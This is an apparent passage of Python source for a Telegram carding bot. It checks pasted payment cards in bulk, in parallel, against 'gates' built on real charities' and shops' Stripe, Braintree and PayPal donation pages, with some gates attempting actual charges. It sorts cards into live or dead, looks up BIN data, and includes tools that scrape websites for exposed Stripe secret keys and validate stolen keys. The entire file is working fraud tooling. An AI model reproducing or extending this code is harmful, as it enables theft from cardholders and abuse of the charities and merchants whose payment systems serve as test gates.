    if raw_text.startswith('/bulk'):
        raw_text = raw_text[5:].strip()
    elif raw_text.startswith('/b '):
        raw_text = raw_text[2:].strip()
    
    if not raw_text:
        await update.message.reply_text(
            "<b>📦 Bulk Check (up to 25 cards)</b>\n\n"
            "Paste cards after the command:\n"
            "<code>/bulk\n"
            "4111111111111111|05|26|123\n"
            "5500000000000004|12|25|999</code>\n\n"
            "<b>Supported formats:</b>\n"
            "• <code>CARD|MM|YY|CVV</code>\n"
            "• <code>CARD MM/YY CVV</code>\n"
            "• <code>CARD-separated,05,26,123</code>",
            parse_mode='HTML'
        )
        return
    
    # Normalize all cards from input
    cards = normalize_card_input(raw_text)
    
    if not cards:
        await update.message.reply_text("❌ No valid cards found. Use format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    if len(cards) > MAX_BULK_CARDS:
        await update.message.reply_text(f"❌ Maximum {MAX_BULK_CARDS} cards allowed. Found {len(cards)}.", parse_mode='HTML')
        return
    
    status_msg = await update.message.reply_text(
        f"<b>📦 Bulk Check Started</b>\n\n"
        f"<b>Cards:</b> {len(cards)}\n"
        f"<b>Gateway:</b> Stripe Auth\n"
        f"<b>Status:</b> Processing...",
        parse_mode='HTML'
    )
    
    approved_count = 0
    declined_count = 0
    
    for idx, card_input in enumerate(cards, 1):
        parts = card_input.split('|')
        card_num, card_mon, card_yer, card_cvc = parts[0], parts[1], parts[2], parts[3]
        
        result, proxy_ok = await call_gateway_with_timeout(
            stripe_auth_check, card_num, card_mon, card_yer, card_cvc, 
            timeout=22, proxy=PROXY, gateway_name='stripe_auth'
        )
        
        # Determine status
        status = ApprovalStatus.DECLINED
        if result and "Error" not in result:
            if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid", "ccn", "live"]):
                status = ApprovalStatus.APPROVED
            elif "cvv" in result.lower():
                status = ApprovalStatus.CVV_ISSUE
            elif "insufficient" in result.lower():
                status = ApprovalStatus.INSUFFICIENT_FUNDS
        
        is_live = status in [ApprovalStatus.APPROVED, ApprovalStatus.CVV_ISSUE, ApprovalStatus.INSUFFICIENT_FUNDS]
        
        if is_live:
            approved_count += 1
            bank_name, country = lookup_bin_info(card_num)
            
            formatted_response = await format_and_cache_response(
                gateway_name="Stripe Auth",
                card_input=card_input,
                status=status,
                message=result,
                elapsed_sec=0.5,
                security_type=detect_security_type(result),
                vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
                proxy_alive=proxy_ok,
                bank_name=bank_name,
                country=country
            )
            await status_msg.reply_text(formatted_response, parse_mode='HTML')
        else:
            declined_count += 1
        
        # Update progress every 5 cards
        if idx % 5 == 0:
            try:
                await status_msg.edit_text(
                    f"<b>📦 Bulk Check Progress</b>\n\n"
                    f"<b>Progress:</b> {idx}/{len(cards)}\n"
                    f"<b>✅ Live:</b> {approved_count}\n"
                    f"<b>❌ Dead:</b> {declined_count}",
                    parse_mode='HTML'
                )
            except:
                pass
        
        # Small delay between checks
        await asyncio.sleep(2)
    
    # Final summary
    try:
        await status_msg.edit_text(
            f"<b>✅ Bulk Check Complete</b>\n\n"
            f"<b>Total Cards:</b> {len(cards)}\n"
            f"<b>✅ Live:</b> {approved_count}\n"
            f"<b>❌ Dead:</b> {declined_count}\n"
            f"<b>Success Rate:</b> {round(approved_count/len(cards)*100, 1) if cards else 0}%",
            parse_mode='HTML'
        )
    except:
        pass


# ============================================================================
# MULTI-GATEWAY PARALLEL CHECK
# ============================================================================

# Define available gateways for parallel checking
AUTH_GATEWAYS = [
    ("Stripe Auth", stripe_auth_check, "stripe_auth"),
    ("Braintree", braintree_check, "braintree_auth"),
    ("Shopify", shopify_nano_check, "shopify"),
    ("Lions Club", lions_club_check, "lions_club"),
    ("Pariyatti", pariyatti_auth_check, "pariyatti"),
    ("AdEspresso", adespresso_auth_check, "adespresso"),
    ("Stripe 20", stripe_20_check, "stripe_20"),
]

CHARGE_GATEWAYS = [
    ("Stripe Charge", stripe_charge_check, "stripe_charge"),
    ("PayPal $5", paypal_charge_check, "paypal_charge"),
    ("Bell Alliance", bellalliance_charge_check, "bellalliance"),
    ("Stripe Charity", stripe_charity_check, "stripe_charity"),
]

AUTH_FALLBACKS = {
    'stripe_auth': ['braintree_auth', 'shopify_auth'],
    'braintree_auth': ['stripe_auth', 'shopify_auth'],
    'shopify_auth': ['stripe_auth', 'braintree_auth'],
    'adespresso': ['braintree_auth'],
    'pariyatti': ['stripe_auth'],
}


def get_auth_gateway_by_name(name):
    """Get auth gateway function by name"""
    gateway_map = {
        'stripe_auth': stripe_auth_check,
        'braintree_auth': braintree_auth_check,
        'shopify_auth': shopify_nano_check,
        'adespresso': adespresso_auth_check,
        'pariyatti': pariyatti_auth_check,
        'lions_club': lions_club_check,
        'stripe_20': stripe_20_check,
    }
    return gateway_map.get(name)


async def try_with_fallback(primary_name, primary_fn, card_num, card_mon, card_yer, card_cvc, fallback_map=None):
    """Try primary gateway, fall back to alternates on gateway errors"""
    result, proxy_ok = await call_gateway_with_timeout(
        primary_fn, card_num, card_mon, card_yer, card_cvc,
        timeout=20, retry_on_timeout=True, proxy=PROXY, gateway_name=primary_name
    )
    
    result_type = classify_result(result)
    
    if result_type in ['declined', 'live']:
        return (result, proxy_ok, primary_name)
    
    if fallback_map and primary_name in fallback_map:
        for fallback_name in fallback_map[primary_name]:
            fallback_fn = get_auth_gateway_by_name(fallback_name)
            if not fallback_fn:
                continue
            
            fb_result, fb_proxy_ok = await call_gateway_with_timeout(
                fallback_fn, card_num, card_mon, card_yer, card_cvc,
                timeout=20, retry_on_timeout=False, proxy=PROXY, gateway_name=fallback_name
            )
            
            fb_result_type = classify_result(fb_result)
            if fb_result_type != 'error':
                return (fb_result, fb_proxy_ok, fallback_name)
    
    return (result, proxy_ok, primary_name)


async def run_gateway_check(gateway_name, gateway_fn, card_num, card_mon, card_yer, card_cvc):
    """Run a single gateway check and return result with timing"""
    start_time = time.time()
    try:
        result, proxy_ok = await call_gateway_with_timeout(
            gateway_fn, card_num, card_mon, card_yer, card_cvc, 
            timeout=20, retry_on_timeout=False, proxy=PROXY, gateway_name=gateway_name
        )
        elapsed = round(time.time() - start_time, 1)
        
        # Determine status
        status = "❌ DECLINED"
        if result and "Error" not in result and "TIMEOUT" not in result:
            result_lower = result.lower()
            if any(kw in result_lower for kw in ["charged", "approved", "success", "accesstoken", "cartid", "ccn", "live"]):
                status = "✅ APPROVED"
            elif "cvv" in result_lower:
                status = "⚠️ CVV ISSUE"
            elif "insufficient" in result_lower:
                status = "💰 INSUFF"
        elif "TIMEOUT" in result:
            status = "⏱️ TIMEOUT"
        
        return (gateway_name, status, elapsed, result[:60] if result else "No response")
    except Exception as e:
        elapsed = round(time.time() - start_time, 1)
        return (gateway_name, "❌ ERROR", elapsed, str(e)[:40])


async def allauth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Check cards against ALL auth gateways simultaneously.
    Usage: /allauth CARD|MM|YY|CVV (supports up to 25 cards)
    """
    raw_text = update.message.text
    for prefix in ['/allauth ', '/aa ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "<b>🔄 All Auth Gates Check</b>\n\n"
            "Checks cards against all auth gateways simultaneously.\n"
            "Supports 1-25 cards.\n\n"
            "<b>Usage:</b> <code>/allauth CARD|MM|YY|CVV</code>\n\n"
            f"<b>Gates ({len(AUTH_GATEWAYS)}):</b> " + ", ".join([g[0] for g in AUTH_GATEWAYS]),
            parse_mode='HTML'
        )
        return
    
    cards = normalize_card_input(raw_text)
    if not cards:
        await update.message.reply_text("❌ Invalid card format. Use: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    if len(cards) > 25:
        cards = cards[:25]
        await update.message.reply_text("⚠️ Limited to 25 cards. Processing first 25.", parse_mode='HTML')
    
    status_msg = await update.message.reply_text(
        f"<b>🔄 Checking {len(cards)} card(s) on All Auth Gates...</b>\n"
        f"<b>Gates:</b> {len(AUTH_GATEWAYS)} per card",
        parse_mode='HTML'
    )
    
    all_results = []
    
    for card_input in cards:
        parts = card_input.split('|')
        card_num, card_mon, card_yer, card_cvc = parts[0], parts[1], parts[2], parts[3]
        bin_info = lookup_bin_info(card_num, extended=True)
        
        tasks = [
            run_gateway_check(name, fn, card_num, card_mon, card_yer, card_cvc)
            for name, fn, key in AUTH_GATEWAYS
        ]
        
        results = await asyncio.gather(*tasks)
        
        approved = []
        declined = []
        
        for gateway_name, status, elapsed, message in results:
            line = f"{gateway_name}: {status} ({elapsed}s)"
            if "✅" in status or "⚠️" in status or "💰" in status:
                approved.append(line)
            else:
                declined.append(line)
        
        card_result = f"<b>Card:</b> <code>{card_num}|{card_mon}|{card_yer}|{card_cvc}</code>\n"
        card_result += f"<b>BIN:</b> {bin_info['flag']} {bin_info['country']} | {bin_info['brand']}\n"
        
        if approved:
            card_result += f"<b>✅ LIVE ({len(approved)}):</b> " + ", ".join(approved) + "\n"
        else:
            card_result += f"<b>❌ DEAD:</b> All {len(declined)} gates declined\n"
        
        all_results.append(card_result)
        
        await asyncio.sleep(0.5)
    
    response = f"<b>🔄 All Auth Gates Results</b>\n\n"
    response += "\n".join(all_results)
    
    await status_msg.edit_text(response, parse_mode='HTML')


async def allcharge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    Check cards against ALL charge gateways simultaneously.
    Usage: /allcharge CARD|MM|YY|CVV (supports up to 25 cards)
    
    WARNING: This will attempt actual charges on the card!
    """
    raw_text = update.message.text
    for prefix in ['/allcharge ', '/ac ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    if not raw_text:
        await update.message.reply_text(
            "<b>💳 All Charge Gates Check</b>\n\n"
            "Checks cards against all charge gateways simultaneously.\n"
            "Supports 1-25 cards.\n"
            "<b>⚠️ WARNING:</b> This will attempt actual charges!\n\n"
            "<b>Usage:</b> <code>/allcharge CARD|MM|YY|CVV</code>\n\n"
            f"<b>Gates ({len(CHARGE_GATEWAYS)}):</b> " + ", ".join([g[0] for g in CHARGE_GATEWAYS]),
            parse_mode='HTML'
        )
        return
    
    cards = normalize_card_input(raw_text)
    if not cards:
        await update.message.reply_text("❌ Invalid card format. Use: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    if len(cards) > 25:
        cards = cards[:25]
        await update.message.reply_text("⚠️ Limited to 25 cards. Processing first 25.", parse_mode='HTML')
    
    status_msg = await update.message.reply_text(
        f"<b>💳 Checking {len(cards)} card(s) on All Charge Gates...</b>\n"
        f"<b>Gates:</b> {len(CHARGE_GATEWAYS)} per card\n"
        f"<b>⚠️ Attempting real charges!</b>",
        parse_mode='HTML'
    )
    
    all_results = []
    
    for card_input in cards:
        parts = card_input.split('|')
        card_num, card_mon, card_yer, card_cvc = parts[0], parts[1], parts[2], parts[3]
        bin_info = lookup_bin_info(card_num, extended=True)
        
        tasks = [
            run_gateway_check(name, fn, card_num, card_mon, card_yer, card_cvc)
            for name, fn, key in CHARGE_GATEWAYS
        ]
        
        results = await asyncio.gather(*tasks)
        
        approved = []
        declined = []
        
        for gateway_name, status, elapsed, message in results:
            line = f"{gateway_name}: {status} ({elapsed}s)"
            if "✅" in status or "⚠️" in status or "💰" in status:
                approved.append(line)
            else:
                declined.append(line)
        
        card_result = f"<b>Card:</b> <code>{card_num}|{card_mon}|{card_yer}|{card_cvc}</code>\n"
        card_result += f"<b>BIN:</b> {bin_info['flag']} {bin_info['country']} | {bin_info['brand']}\n"
        
        if approved:
            card_result += f"<b>✅ CHARGED ({len(approved)}):</b> " + ", ".join(approved) + "\n"
        else:
            card_result += f"<b>❌ DECLINED:</b> All {len(declined)} gates declined\n"
        
        all_results.append(card_result)
        
        await asyncio.sleep(0.5)
    
    response = f"<b>💳 All Charge Gates Results</b>\n\n"
    response += "\n".join(all_results)
    
    await status_msg.edit_text(response, parse_mode='HTML')


async def paypal_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """PayPal Charge - supports single card or batch of up to 25 cards"""
    raw_text = update.message.text
    for prefix in ['/pp ', '/paypal_charge ', '/paypal ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, paypal_charge_check, "PayPal Charge", "paypal_charge")


async def mass_paypal_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=paypal_charge_check, gateway_name='PayPal Charge')


async def paypal_donate_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """PayPal Donate $0.01 - supports single card or batch of up to 25 cards"""
    raw_text = update.message.text
    for prefix in ['/pp01 ', '/paypal_donate ', '/pp01']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, paypal_donate_check, "PayPal Donate $0.01", "paypal_donate")


async def mass_paypal_donate_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=paypal_donate_check, gateway_name='PayPal Donate $0.01')


async def stripe_charity_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stripe Charity gate - uses verified working PKs from foe.org and charitywater.org
    Supports up to 25 cards on separate lines"""
    
    # Get full message text to support multi-line input
    full_text = update.message.text or ""
    lines = full_text.strip().split('\n')
    
    # Parse cards from all lines
    cards = []
    for i, line in enumerate(lines):
        line = line.strip()
        # First line has the command, remove it
        if i == 0:
            line = line.replace('/sc2', '').replace('/stripe_charity', '').strip()
        
        if not line or '|' not in line:
            continue
        
        parts = line.split('|')
        if len(parts) == 4:
            card_num = parts[0].strip()
            if card_num.isdigit() and len(card_num) >= 13:
                cards.append({
                    'input': line,
                    'num': card_num,
                    'mon': parts[1].strip(),
                    'yer': parts[2].strip()[-2:],
                    'cvc': parts[3].strip()
                })
    
    if not cards:
        await update.message.reply_text("❌ Please provide card(s) in format: CARD|MM|YY|CVV\n\nYou can check up to 25 cards at once, one per line.", parse_mode='HTML')
        return
    
    # Limit to 25 cards
    if len(cards) > 25:
        cards = cards[:25]
        await update.message.reply_text(f"⚠️ Limited to first 25 cards", parse_mode='HTML')
    
    # Single card - use original flow
    if len(cards) == 1:
        card = cards[0]
        processing = await update.message.reply_text(f"⏳ Checking with Stripe Charity Auth gateway...\n{get_proxy_status_emoji()}")
        start_time = time.time()
        result, proxy_ok = await call_gateway_with_timeout(stripe_charity_check, card['num'], card['mon'], card['yer'], card['cvc'], timeout=22, proxy=PROXY, gateway_name='stripe_charity')
        elapsed_sec = round(time.time() - start_time, 2)
        
        status = ApprovalStatus.DECLINED
        if result and "Error" not in result:
            if "APPROVED" in result.upper():
                status = ApprovalStatus.APPROVED
            elif "CVV" in result.upper() or "CVC" in result.upper():
                status = ApprovalStatus.CVV_ISSUE
            elif "INSUFFICIENT" in result.upper() or "CCN" in result.upper():
                status = ApprovalStatus.INSUFFICIENT_FUNDS
        
        bank_name, country = lookup_bin_info(card['num'])
        
        formatted_response = await format_and_cache_response(
            gateway_name="Stripe Charity Auth",
            card_input=card['input'],
            status=status,
            message=result,
            elapsed_sec=elapsed_sec,
            security_type=detect_security_type(result),
            vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
            proxy_alive=proxy_ok,
            bank_name=bank_name,
            country=country,
            amount_usd=1.00
        )
        
        await processing.edit_text(formatted_response, parse_mode='HTML')
        return
    
    # Multiple cards - batch check (each card gets individual response like single check)
    for idx, card in enumerate(cards, 1):
        processing = await update.message.reply_text(
            f"⏳ Checking card {idx}/{len(cards)} with Stripe Charity Auth...\n{get_proxy_status_emoji()}",
            parse_mode='HTML'
        )
        
        start_time = time.time()
        result, proxy_ok = await call_gateway_with_timeout(stripe_charity_check, card['num'], card['mon'], card['yer'], card['cvc'], timeout=22, proxy=PROXY, gateway_name='stripe_charity')
        elapsed_sec = round(time.time() - start_time, 2)
        
        status = ApprovalStatus.DECLINED
        if result and "Error" not in result:
            if "APPROVED" in result.upper():
                status = ApprovalStatus.APPROVED
            elif "CVV" in result.upper() or "CVC" in result.upper():
                status = ApprovalStatus.CVV_ISSUE
            elif "INSUFFICIENT" in result.upper() or "CCN" in result.upper():
                status = ApprovalStatus.INSUFFICIENT_FUNDS
        
        bank_name, country = lookup_bin_info(card['num'])
        
        formatted_response = await format_and_cache_response(
            gateway_name="Stripe Charity Auth",
            card_input=card['input'],
            status=status,
            message=result,
            elapsed_sec=elapsed_sec,
            security_type=detect_security_type(result),
            vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
            proxy_alive=proxy_ok,
            bank_name=bank_name,
            country=country,
            amount_usd=1.00
        )
        
        await processing.edit_text(formatted_response, parse_mode='HTML')
        
        # Small delay between checks
        if idx < len(cards):
            await asyncio.sleep(1)


async def mass_stripe_charity_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=stripe_charity_check, gateway_name='Stripe Charity Auth')


async def braintree_laguna_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Braintree Laguna gate - uses parts.lagunatools.com WooCommerce"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text("Checking with Braintree Auth gateway...\n" + get_proxy_status_emoji())
    result, proxy_ok = await call_gateway_with_timeout(braintree_laguna_check, card_num, card_mon, card_yer, card_cvc, timeout=45, proxy=PROXY, gateway_name='braintree_laguna')
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if "APPROVED" in result.upper():
            status = ApprovalStatus.APPROVED
        elif "CVV" in result.upper() or "CVC" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
        elif "INSUFFICIENT" in result.upper():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="Braintree Auth (Laguna)",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=0.5,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_braintree_laguna_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=braintree_laguna_check, gateway_name='Braintree Auth (Laguna)')


async def lions_club_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Lions Club $5 charge gate - uses lionsclubs.org donation page"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text("Checking with Lions Club $5 gate...\n" + get_proxy_status_emoji())
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(lions_club_check, card_num, card_mon, card_yer, card_cvc, timeout=45, proxy=None, gateway_name='lions_club')
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if "CHARGED" in result.upper():
            status = ApprovalStatus.APPROVED
        elif "CCN LIVE" in result.upper():
            status = ApprovalStatus.FRAUD_CHECK
        elif "CVV" in result.upper() or "CVC" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
        elif "INSUFFICIENT" in result.upper():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="Lions Club $5",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Charged $5" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=5.00
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_lions_club_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=lambda n, m, y, c, proxy=None: lions_club_check(n, m, y, c, None), gateway_name='Lions Club $5')


async def foe_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Friends of Earth AUTH gate - uses StripeFlow helper"""
    await single_stripe_verified_check(update, context, foe_check, "Stripe Auth $0")


async def charitywater_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Charity Water AUTH gate - uses StripeFlow helper"""
    await single_stripe_verified_check(update, context, charitywater_check, "Stripe Auth $0")


async def donorschoose_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """DonorsChoose AUTH gate - uses StripeFlow helper"""
    await single_stripe_verified_check(update, context, donorschoose_check, "Stripe Auth $0")


async def newschools_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """NewSchools AUTH gate - uses StripeFlow helper"""
    await single_stripe_verified_check(update, context, newschools_check, "Stripe Auth $0")


async def ywca_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """YWCA AUTH gate - uses StripeFlow helper"""
    await single_stripe_verified_check(update, context, ywca_check, "Stripe Auth $0")


async def single_stripe_verified_check(update, context, check_fn, gate_name):
    """Generic handler for Stripe verified auth gates"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text(f"Checking with {gate_name}...\n" + get_proxy_status_emoji())
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(check_fn, card_num, card_mon, card_yer, card_cvc, timeout=45, proxy=None, gateway_name=gate_name)
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if "CCN LIVE" in result.upper() or "PAYMENT METHOD" in result.upper():
            status = ApprovalStatus.FRAUD_CHECK
        elif "CVV" in result.upper() or "CVC" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
        elif "INSUFFICIENT" in result.upper():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name=gate_name,
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="CCN Live" if status == ApprovalStatus.FRAUD_CHECK else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country,
        amount_usd=0.00
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_foe_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=foe_check, gateway_name='Stripe Auth $0')


async def mass_charitywater_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=charitywater_check, gateway_name='Stripe Auth $0')


async def mass_donorschoose_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=donorschoose_check, gateway_name='Stripe Auth $0')


async def mass_newschools_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=newschools_check, gateway_name='Stripe Auth $0')


async def mass_ywca_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=ywca_check, gateway_name='Stripe Auth $0')


async def sk_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """SK-based $1 charge gate"""
    if not context.args:
        await update.message.reply_text("Usage: /skc CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"Checking with SK Charge ($1)...\n{get_proxy_status_emoji()}")
    
    from gates.stripe_sk_charge import stripe_sk_charge_1
    result, proxy_ok = await asyncio.to_thread(stripe_sk_charge_1, card_num, card_mon, card_yer, card_cvc)
    
    status = ApprovalStatus.DECLINED
    if result:
        if "charged" in result.lower():
            status = ApprovalStatus.APPROVED
        elif "ccn live" in result.lower():
            status = ApprovalStatus.FRAUD_CHECK
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    formatted_response = await format_and_cache_response(
        gateway_name="SK Charge ($1)",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=1.0,
        security_type=detect_security_type(result),
        vbv_status="Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_sk_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    from gates.stripe_sk_charge import stripe_sk_charge_1
    await mass_with_gateway(update, context, gateway_fn=stripe_sk_charge_1, gateway_name='SK Charge $1')


async def sk_validate_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Validate a Stripe secret key"""
    if not context.args:
        await update.message.reply_text(
            "<b>SK Validator</b>\n\n"
            "Usage: <code>/sk sk_live_xxxxx</code>\n\n"
            "Validates Stripe secret key and shows account info.",
            parse_mode='HTML'
        )
        return
    
    sk_key = context.args[0].strip()
    processing = await update.message.reply_text("Validating SK...")
    
    from gates.sk_validator import validate_stripe_sk, format_sk_response
    valid, info = await asyncio.to_thread(validate_stripe_sk, sk_key)
    response = format_sk_response(sk_key, valid, info)
    
    await processing.edit_text(response, parse_mode='HTML')


async def pk_finder_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """PK Finder - Scan website for Stripe public/secret keys"""
    if not context.args:
        await update.message.reply_text(
            "<b>🔑 PK/SK Finder</b>\n\n"
            "Usage: <code>/pk https://example.com</code>\n\n"
            "Scans website for:\n"
            "• Stripe public keys (pk_live_*)\n"
            "• Stripe secret keys (sk_live_*) ⚠️\n"
            "• Payment gateways (Stripe/PayPal/Braintree)\n"
            "• Platform detection (WordPress/Shopify/WooCommerce)\n"
            "• AJAX endpoints and nonces",
            parse_mode='HTML'
        )
        return
    
    url = context.args[0].strip()
    processing = await update.message.reply_text(f"🔍 Scanning <code>{url}</code>...", parse_mode='HTML')
    
    try:
        from tools.tools.pk_finder import find_stripe_pk
        result = await find_stripe_pk(url)
        
        # Format response
        response_lines = [
            f"<b>━━━━━ PK/SK FINDER ━━━━━</b>\n",
            f"<b>URL:</b> <code>{result.url}</code>",
            f"<b>Status:</b> {result.status}",
        ]
        
        if result.platform:
            response_lines.append(f"<b>Platform:</b> {result.platform}")
        
        if result.gateways:
            response_lines.append(f"<b>Gateways:</b> {', '.join(result.gateways)}")
        
        if result.pk_found and result.pk_key:
            response_lines.append(f"\n<b>🔓 Public Key:</b>\n<code>{result.pk_key}</code>")
        
        if result.sk_found and result.sk_key:
            response_lines.append(f"\n<b>⚠️ SECRET KEY EXPOSED:</b>\n<code>{result.sk_key}</code>")
        
        if result.nonce_found:
            response_lines.append(f"\n<b>WP Nonce:</b> <code>{result.nonce_value}</code>")
        
        if result.ajax_found:
            response_lines.append("<b>AJAX:</b> admin-ajax.php found")
        
        if result.captcha_detected:
            response_lines.append(f"<b>Captcha:</b> {result.captcha_type}")
        
        if result.waf_detected:
            response_lines.append(f"<b>WAF:</b> {result.waf_type}")
        
        response_lines.append(f"\n<b>Pages Scanned:</b> {len(result.pages_scanned)}")
        response_lines.append("<b>━━━━━━━━━━━━━━━━━━━━</b>")
        
        await processing.edit_text("\n".join(response_lines), parse_mode='HTML')
        
    except Exception as e:
        await processing.edit_text(f"❌ Scan failed: {str(e)[:100]}", parse_mode='HTML')


async def extrap_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """BIN Extrapolator - Discover live card patterns"""
    if not context.args:
        await update.message.reply_text(
            "<b>🎯 BIN Extrapolator v3</b>\n\n"
            "Usage: <code>/extrap 414720</code>\n"
            "Or: <code>/extrap 414720 shopify 25</code>\n\n"
            "Options:\n"
            "• BIN: 6-8 digit base BIN\n"
